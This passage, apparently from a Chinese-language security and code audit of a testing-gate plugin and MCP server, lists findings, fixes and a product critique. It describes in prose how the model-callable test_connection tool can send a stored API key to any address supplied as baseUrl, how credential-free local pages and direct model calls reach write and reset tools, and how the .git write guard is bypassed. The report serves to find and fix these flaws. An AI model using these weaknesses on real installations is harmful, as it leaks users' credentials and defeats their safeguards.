- 直接 `tools/call` 调用 `settings_update`（修改项目预算）返回 `isError: false` 成功执行；调用 `project_run` 返回 `isError: false` 成功运行测试。
- 此外 `strictRoots` 只限制 `test_gate_*` 等少数工具的 `resolveRoot`，而通过 `projects` 服务的工具以 `initialRoots` 绑定（这一点是安全的），但本机网页无需任何凭证即可在授权目录内跑任意测试代码、重置基线、改配置。

**修复建议**：无 `--token` 时仅允许 `Origin` 为空（命令行/本地非浏览器客户端）或显式传入 `--allowed-origins`；默认不允许 `localhost:*` 网页来源跨域调用写工具，或者启动时自动生成随机 token 并打印在控制台供面板/隧道使用。文档中“默认仅监听 127.0.0.1 并强制 Origin 校验”给人的安全感过强。

---

### [P2] F-13 · 发布打包、市场描述与版本/文档同步多处不一致 · [混合]

1. **市场清单描述过时**（`marketplace.json:15-17`、`.claude-plugin/marketplace.json:15-17`）：仍写“MCP tools status/run/reset/family_skills”和“MCP 四工具”，而实际暴露 26~29 个工具。`.zcode-plugin/plugin.json:4` 和 `README.md:116` 仍写 `skills/<22 个技能>` 或“插件整包已自带全部 22 个技能”（`tools/install.mjs:10, 48` 注释、代码列表仍是旧的 22 个路径结构，其中 `gate-preflight`、`tdd-loop` 放在 `GATE_SKILLS` 顶层 `skills/` 目录下——它们实际在 `catalog/skills/`，`FAMILY_SKILLS` 19 个里少了 `gate-preflight`/`tdd-loop`，`GATE_SKILLS` 目录假定写错但代码里用了 `skills/` 拼接）。**注意**：`tools/install.mjs:107-110` 的 `--legacy-skills` 分支对 `gate-preflight`/`tdd-loop` 不在 `FAMILY_SKILLS` 中所以没走 fallback，而 `sync.mjs:85-88` 对 `GATE_SKILLS` 有 `srcTop/srcCat` fallback 处理正确——`install.mjs` 的 legacy 分支只对 `FAMILY_SKILLS` 里的目录做 fallback 是正确的，但 `GATE_SKILLS` 常量注释错误。真正的问题是 `install.mjs` 的版本门控只对 ZCode 生效，Antigravity 分支（第 144-174 行）若目标目录原本没有 `plugin.json`（首次部署或用户改过路径）时 `installedVer` 为 null，会**无版本门控直接覆盖安装**；并且 `copyTree` 从不清理 `lib/`、`mcp/` 下已被删除/重命名的旧文件（例如重命名后的孤儿模块会一直残留在宿主缓存里被 `import` 到）。
2. **`README.md:148` 命令残留乱码/占位符**：`zcode plugins update e2e-suite@e2e-suite`（应为 `e2e-suite@e2e-suite`）。
3. **`README.md:176` 描述过时**：仍写“`family_skills` 只发现与排程，不加载技能”，但 v1.4.0 的 `family_skills` 已支持 `skill` 参数读取技能正文（`runtime.mjs:334`、描述 `传入 skill 可按需读取单个已开启技能的正文`）。
4. **`README.md:20, 80` 与 CHANGELOG 的工具命名空间说明**：`README.md:55` 说自动基线支持 Vitest/Jest（`PROTECTED_RUNNERS` 确实包含 vitest/jest），但 `README.md:20` 说“受控修复与自动补测受测试文件和 Git 写入检查约束”未提示当前 Git 检查可绕过且会误拦只读。
5. **`tools/verify-panel.mjs` 环境变量泄漏**（见 F-07）和 CI 中 `npm install playwright@1.64.1` 与本地 bun 缓存 1.66.1 版本漂移：CI 固定 1.64.1 而本地用户容易拿到新版 Playwright 导致浏览器 revision 不匹配（本次本机实测 1.66.1 需要 chromium 1260，而本机已有 1243/1248/1252）。

---

### [P3] F-14 · Node 默认 `npm test` 发现范围把库文件 `test-safety.mjs` 计为一个测试通过

**位置**：`package.json:7`（`"test": "node --test"`）、`e2e-suite/lib/test-safety.mjs`

**实测**：TAP 输出首条为 `ok 1 - e2e-suite\lib\test-safety.mjs`（`type: 'test'`，耗时 700ms+）。Node 原生 `--test` 默认匹配 `**/test-*.js|mjs|cjs` 等命名模式，因此把 `lib/test-safety.mjs` 当成了一个顶层测试文件直接 import 后算通过（白白多花约 1 秒子进程开销，且污染测试计数）。项目自称“测试命名空间规范”（要求 `<module>.test.mjs` 或 `test_<module>.py`），自身的 `test-safety.mjs` 放在 `lib/` 下恰好撞上 Node 内置的 `test-*` glob 规则。
**建议**：将根 `package.json` 的 `test` 脚本改为显式目录/通配（如 `node --test "tests/**/*.test.mjs"`，同时把 CI 非 Node 版本兼容考虑进去，或把 `test-safety.mjs` 改名为 `test-safety-guard.mjs`？改名仍匹配 `test-*`——更稳妥是改名为 `safety-guard.mjs` 或改 `test` 脚本路径）。

---

## 四、架构与可维护性观察（非阻塞项）

1. **巨型单文件与多入口状态共享复杂度偏高**：
   - `project.html` 4,735 行（单文件 UI）、`gate-core.mjs` 1,465 行、`tasks.mjs` 1,076 行、`l5-assets.mjs` 730 行。`tasks.mjs` 内部 `callTask` 有十余个隐式分支（`implicitWrite` / `implicitTask` / `autoVerify` / `requestHash` 收据去重），函数入口的状态机和 Worker 跨线程隔离叠加后非常难推理。
2. **存储原子性与跨进程并发**：
   - `project-store.mjs` 的 `atomicWriteFile` 用临时文件 + rename，Windows 下已处理 EPERM/EBUSY 重试；`publish` 用硬链接保证版本号 CAS（`EEXIST` 冲突检测），这是好的设计。
   - 但多个进程同时跑测试时，`dirty` 标记文件（`gate-core.mjs:227` `appendFileSync`）与 `quarantine.json`（读改写非事务）在多进程并发收工时会互相覆盖；`runData` 追加后 `clearMarker` 只比对前缀（第 928-933 行）设计合理，但多实例 `runGate` 并发跑同一项目仍会重复跑全量测试。
3. **`task_start` 无基线时先跑两次全量测试**：
   - `tasks.mjs:275` 当无 `protection` 时先 `runGate({ prepare: true })` 建基线，随后第 285-286 行 `if (!initialRun)` 逻辑跳过了第二次（因为 `initialRun` 已非空）——逻辑上是对的。但若已有 `protection` 且有 `committedRegressions`（`head !== baseline.commit`），`runGate` 走严格模式，隔离条件（`tasks.mjs:288-297`）较严格且依赖 `initialRun.reason === 'strict-failures'`，若同时触发 `assertion-review` 或 `coverage-reduced` 会正确拒绝（已有测试覆盖）。
4. **密钥明文落盘已有明确 UI 提示，但权限位在 Windows 上无效**：
   - `atomicWriteJson` 指定 `mode: 0o600`，Windows NTFS 会忽略 POSIX mode（仅表示只读位），这与 README “API Key 模式使用本机明文文件”提示一致，建议在文档中补充“同机其他用户账户在 ACL 允许下仍可读”的提醒。
5. **Hindsight 历史记忆滞后导致的误导**：
   - Hindsight 多页仍写着“版本 1.3.3 / 未发布 / `npm test` 285 项 / 22 个工具 <13,413 字节”，与实际代码（1.4.0、默认 29 个工具）已不一致。基于这些记忆做回归或验收很容易漏掉指标回退（例如本次 29 个工具 16.4 KB 就没有测试拦住）。

---

## 五、已核实无问题或排除的初步疑虑（留档防重复审查）

为避免后续审查重复走弯路，以下本轮排查过但未成立的怀疑予以排除：

- Codex `.codex-plugin/mcp.json` 中 `args: ["./mcp/server.mjs"]`、`cwd: "."`：经本机 Codex CLI 0.163 / 0.177 在隔离 `CODEX_HOME` 中实际安装验证，`mcp get` 显示 `cwd` 被解析为插件安装根目录（`.../cache/<mkt>/<name>/<ver>/.`），路径有效。
- L5 `runIsolatedGate` 走 `gate-cli.mjs` 时是否会被 TIA 子集缩窄：`gate-cli.mjs:91` 调用 `runGate` 传了 `force: true, full: true` 且 `--ci` 开启 `ci: true`，`gate-core` 中 TIA 选择要求 `!force && context.schedule.reason === 'unmapped'` 路径限制（第 1052 行 `allowBaseSelect` 和 `!context.feedbackOnly && context.schedule.reason === 'unmapped'` 中 `context.schedule.reason` 在 `full: true` 时为 `'full-requested'`），不会缩成子集。
- `task` 的 `handoffInventory` 快速路径是否会漏掉冻结测试文件内容 hash 变化：`task-assets.mjs:144-148` 每次都会重新 `readFileSync` 计算 sha256，即使 `cached` 命中也比对 `digest`，冻结检查可信。
- 测试内 `.replace('.git/config', ...)` 字符串会被 `inspectTests` 误报：不会，`hasGitInternalIo` 有前置 `JS_IO_SIGNALS` 检查；本次只实测到 `statSync`/`readFileSync` 这类真调用点被误伤（见 F-05）。
- `panel.html` DOM XSS：面板 UI 大量采用 `el(tag, textContent)` 与 `replaceChildren`，动态文本基本走 `textContent`；少量 `innerHTML` 只用于固定字面量 `<option>` 字符串，未发现用户/测试数据未转义进 `innerHTML` 的路径。
- `stdio` MCP 服务在 Worker 工具调用完成后能否正常退出：实测连续跑 5 个 `test_gate_run` 后关闭 stdin，服务进程在 23ms 内以 code 0 退出；线程数在连续跑 16 次 Worker 任务后稳定（13 → 14 → 14），未出现明显的 Worker 线程无限泄漏（先前怀疑排除）。
- pytest fixture 报错（`ERROR`）在 strict 且工作区有代码改动时是否假绿：实测返回 `block / strict-failures`（`parsePytest` 虽只解析 `FAILED`，但 `failedCount` 的 `pytestFailCount` 汇总行正则未匹配纯 `error` 汇总时 `names` 非空/其他保护路径触发了 block，实测结论为正确拦截）。

---

## 六、修复优先级路线建议（供决策，不在本轮改代码）

建议分三批收敛：

1. **第一批（阻断发布，安全 + 假绿）**
   - F-01：`gate_model test_connection` 切断“新地址借用旧密钥”，修复凭据外泄（同时加最小 MCP 权限/来源约束）。
   - F-02、F-03、F-04：修掉 pytest 全 `xfailed` 假绿、非 `CODE_EXT` 根配置 `clean-turn` 漏检、`describe`/`it` 嵌套基线无法建立。
   - F-07：修 `detectHost` 优先级与测试基架环境变量隔离，让本机 ZCode 终端跑 `npm test` 与 `npm run test:panel` 恢复绿色（不依赖特殊清环境操作）。

2. **第二批（权限与防线收口）**
   - F-06：`tools/call` 与 `tools/list` 统一可见/可执行过滤；`project_reset` / `modules_manage` 真正限定面板来源；补 `tools/list` 工具数与体积预算测试。
   - F-05：修 `.git` 守卫孙进程 `NODE_OPTIONS` 断链；移除静态检查对只读 `statSync`/`readFileSync` 的 `block` 误伤，明确防误写边界。
   - F-08：自动基线加 epoch/取消机制，杜绝 `reset` 后基线复活；后台任务状态统一归属主进程服务。
   - F-12：HTTP 默认无 token 时收紧 `localhost:*` 跨域来源。

3. **第三批（一致性与体验收尾）**
   - F-09（幽灵脏标记自动清理）、F-10（`maskKey` 短密钥与 legacy 配额双算）、F-11（同项目 Worker 互斥与绑定时效复核）。
   - F-13、F-14：同步 README/市场描述（去掉“四工具”、“只排程不读技能”、乱码命令）、把 `test-safety.mjs` 改名或收紧 `npm test` glob；`install.mjs` 补齐孤儿文件清理和版本门控一致性。
   - 本地验证依赖说明：在 `package.json` / README 中明确 `test:panel` 需 `npm install --no-save playwright`（或将 `test:panel` 报错提示写清楚），并固定与 `browsers.json` 匹配的浏览器版本，避免本地 Chromium 版本漂移。

---

## 七、产品层面的整体判断与战略建议（超越单条缺陷的不足）

除了第三节列出的 14 条具体缺陷，如果把当前最新状态（v1.4.0 HEAD + 工作区未提交改动）当成一个整体产品来看，更深层的不足集中在以下 6 个方面。这部分不是修几个 bug 就能消掉的，建议在排下一期开发计划时优先考虑。

### 1. 核心立身之本“判绿可信度”仍不够硬，防假绿与防误伤两头漏

这是测试门禁产品的根本价值所在，但目前两个方向同时存在实证漏洞：

- **假绿没堵住**：pytest 全 `xfailed` 返回 `pass / green` 并写绿史；根目录改 `tsconfig.json` 等非白名单配置直接 `pass / clean-turn`（strict 模式同样放行）。这类问题比“报错拦截”更伤用户信任——用户以为有门禁看着，实际上门禁把失败或未发生的测试当成了绿色。
- **误拦却很重**：只读 `.git/HEAD` 或 `statSync('.git')` 被判 `unsafe-test-asset` 硬拦，测试根本不给跑（本次审查结束回合就被宿主缓存 1.3.3 的旧版规则在本仓 3 个合法测试文件上真实误伤，见 F-05 第 5 点）；普通的 `describe`/`it` 嵌套测试连保护基线都建不起来（F-04）。

**一句话概括**：现在门禁在“看起来像安全栅栏”的静态规则上很重手，在真正决定假绿与漏检的证据解析、用例身份与改动面收集上反而有洞。

### 2. 宣称的安全边界大多是“靠约定 / 藏入口”，服务端缺少硬强制

PoC 暴露的不是某一个参数漏校验，而是安全模型的层级放错了：

- `_meta.ui.visibility: ['app']` 只是 UI 展示提示，服务端却把它下发给模型且 `tools/call` 不拒绝非面板来源（F-06）。ChatGPT HTTP 模式下直接调用 `project_reset` 清基线、`modules_manage` 改配置都成功。
- 工具能力包开关与 `E2E_SUITE_TOOLSET=daily` 精简目录同样只管 `tools/list` 不管 `tools/call`。
- `.git` 写入防护靠 monkey-patch `fs`，测试里执行 `git tag` 或孙进程写文件就能绕过（F-05）。
- **最危险的是本次未提交改动新加的 `test_connection` 借密钥逻辑**：改个 `baseUrl` 就能把磁盘上的全局 API Key 发走，`enabled: false` 都挡不住（F-01）。说明在叠加新交互功能时，缺少一条统一的底线规则：“携带持久凭据或写入授权的请求，必须由明确的授权来源发起，不能由模型传参临时指定目标”。

### 3. 自主智能层（L3–L5）投入产出比偏低，复杂度与风险却先堆起来了

项目目前已有 L3 自动补测、L4 自动修复、L5 资产自进化、QA 助手、盲区扫描、目标守卫、静态边界缺口分析等大量自主模块，但从仓库自己的真实模型验收记录看，收益证据仍然薄弱：

- `docs/reviews/2026-12-21-phase-7-3-acceptance.md` 实测：单次边界错误（负单价应归 0 却返回 -200）从 R8 持续到 R50，常规测试和原隐藏集都漏了，该报告据此给出“暂缓正式发布”的结论。随后补的 `boundary-review`（Phase 7.3 静态边界分析）本质上是“静态猜测哪些分支没测到，猜中就不发 `verified`”。这条路线容易滑向**靠提高 `pending` / `boundary-review` 比例压低 `verified` 发放率**来换取安全感，而不是提升真实故障检出率。
- Hindsight 与验收页记录的 Phase 7 早期盲测中，C 组（开启 L5）曾出现 4/50 净交付（对照组 47/50、44/50）和级联阻塞、Token 暴涨；后续 7.1/7.2 做了恢复路径收敛，但 7.3 报告仍未重新跑“自由会话中模型自主使用插件”的对照实验，现有 49/50 数据来自固定驱动调用工具的实验设计，不能外推到真实 AI 自由使用场景。

**核心矛盾**：确定性门禁（真实跑测试、比用例名、冻断言、保护回滚冲突）是项目最扎实、最有价值的部分；往上叠的 L3–L5 自主写入与猜测层目前维护成本和误拦/复杂度风险大于已证明的净收益。

### 4. 测试验证与真实用户运行环境脱节：“CI 全绿 ≠ 用户本机能跑、真宿主能跑”

本轮实证很典型：

- 在 ZCode Desktop 自带终端里直接跑 `npm test` 必红 1 项、`test:panel` 必挂，GitHub CI 却全绿——根因是测试未清除宿主 shell 环境变量，且 `detectHost` 优先级写反（F-07）。
- `npm test` 默认 glob 把库文件 `e2e-suite/lib/test-safety.mjs` 算成一个通过的测试文件，通过数有水分（F-14）。
- 零依赖原则下 `test:panel` 却需要外部安装 Playwright，且 CI 锁 `1.64.1`、Bun 缓存是 `1.66.1`、本机已有 Chromium 是 1243/1248/1252，导致本地复跑依赖临时手工拼装，结果不可稳定复现。
- 兼容矩阵里 Antigravity、ChatGPT Apps、Codex App 多为 `unverified-external`（这点标注得诚实），意味着“支持多宿主”的证据主体仍是模拟 iframe 与模拟协议，不是真宿主实测。

### 5. 架构复杂度开始反噬可维护性：巨型单文件、隐式状态机、跨线程多套状态

- 巨型文件持续膨胀：`project.html` 4,735 行、`gate-core.mjs` 1,465 行、`tasks.mjs` 1,076 行、`l5-assets.mjs` 730 行。`tasks.mjs` 的 `implicitTask` / `implicitWrite` / `requestId` / `reuseRunId` / `stopKey` / `pendingEdit` / `pendingTest` 组合出的调用分支极多；`decision='pass'` 又承载十几种 `reason`，下游只要漏看一个字段就会误判语义。
- Worker 卸载（`tool-worker.mjs`）为规避主线程阻塞，各自新建独立的 `createProjectService`，导致后台任务 Map、资产/交付缓存、绑定列表在主线程与 Worker 之间不一致（F-08、F-11）。
- MCP stdio 进程随宿主启动一次后常驻，而 hook 每次新起子进程加载磁盘代码，二者版本可能撕裂——本轮审查时“hook 跑的是 1.3.3 旧静态规则、工作区是新版代码”导致的误拦就是这么发生的。
- 关键架构约束缺少机器断言兜底：文档写“22 个工具 / `<13.5 KiB`”，实际 `tools/list` 已到 29 个 / 16.4 KB 而无测试报警（F-06）。

### 6. 发布与版本治理松散，文档与记忆口径滞后

- 本地已提交 `d5fbf15 Release v1.4.0` 但未推送远端、未打 tag、未合入 `origin/main`（远端 main 停在 `v1.3.1`）。其上又叠了 17 个未提交文件（+1,935 行，含模型配置和安全守卫大改）却仍共用 `1.4.0` 版本号；`install.mjs --force` 热覆盖到 `1.3.3` 缓存目录，形成“目录版本号 1.3.3、内容已是 1.4.0+”的混合体，给排查问题带来干扰（本次 Stop hook 误拦与部署后排查就受此影响）。
- 市场清单描述仍写“MCP 四工具”，`README.md:148` 存在乱码命令 `zcode plugins update e2e-suite@e2e-suite`，README 仍写“`family_skills` 只排程不读技能”，均与当前实现不符（F-13）。
- Hindsight 知识页大量停留在“1.3.3 未发布 / 285 测试 / 22 工具”的旧记录，检索记忆做决策或验收时容易把已变化的指标当作当前约束。

---

### 产品层面的行动建议（优先级最高的三件事）

如果下一周期不追求加新能力、只做三件事，建议按以下顺序投入：

1. **收缩战线，先把确定性门禁做到“本机与 CI 一致、判绿可信”**
   - 集中修第一批阻断项：F-01（密钥外泄）、F-02（pytest `xfailed` 假绿）、F-03（根级配置 `clean-turn`）、F-04（`describe` 嵌套建基线）、F-07（环境变量污染与 `detectHost` 优先级）。
   - 验收标准统一为：在干净的 ZCode Desktop 终端里不加任何环境清理前缀，裸跑 `npm test`、`npm run test:pytest`、`npm run test:panel` 全绿。
2. **把安全与工具边界收回到服务端硬强制，减少“纸面防护”**
   - `tools/list` 与 `tools/call` 共用同一个过滤函数（覆盖 `daily` 精简目录、能力包开关、UI-only 工具）。
   - UI-only 工具（`project_reset` 等）真正区分面板调用与模型调用；`test_connection` 严禁把 A 地址保存的密钥发到 B 地址。
   - 把静态文本扫描从“硬 `block` 拦截测试”降级为“提示/隔离运行”，防测试破坏仓库改用在临时克隆或临时 worktree 中执行，而不是靠可绕过的 `fs` monkey-patch。
3. **暂缓继续叠加 L3–L5 新功能，收紧 `verified` 语义并治理工程基线**
   - 明确对用户承诺的边界：“测试通过”不等于“业务逻辑已被独立证明正确”；把容易误拦的静态猜测（如 `boundary-review`）定位成提示或按需开启，不要默认阻断 `verified`。
   - 给 `tools/list` 总工具数与 Schema 字节数、测试文件 glob 范围加单元测试硬锁；统一 MCP 与 hook 的版本校验（发现 hook 与 MCP 代码 buildId 不一致时提示用户重载插件，避免旧缓存混跑）。
   - 发布治理归位：把工作区改动整理后走 `bump.mjs` 新版本号 → 全量验证 → 提交 → 打 tag → 推送远端合并 main；同步更新 README、市场描述与 Hindsight 知识页，不再向已安装版本目录直接热覆盖混合代码。

---

## 八、残余未验证边界

- 本次未调用任何真实外部大模型 API（模型相关验证全部用本地临时 HTTP 端口或假 fetch 实现）。
- 未在真实 Antigravity 桌面客户端、ChatGPT 云端账号、Codex 云端沙箱里做端到端会话联动（沿用项目自身的 `unverified-external` 标注，本机 Codex 仅验证了插件安装与 `mcp get` 配置解析）。
- 未执行远端 GitHub Actions（`origin` 上尚无 v1.4.0 分支/提交），也未在 Linux/macOS 上跑全量测试（当前环境为 Windows 10 x64，CMake/.NET/Go/Rust 运行器未做真实编译器实测，仅审了代码解析逻辑）。
- `docs/reviews/2026-12-21-phase-7-3-acceptance.md` 提到的 47/50 业务故障原始检出率与负单价边界问题，本轮只做静态代码核对，未重跑 50 轮模型盲测。
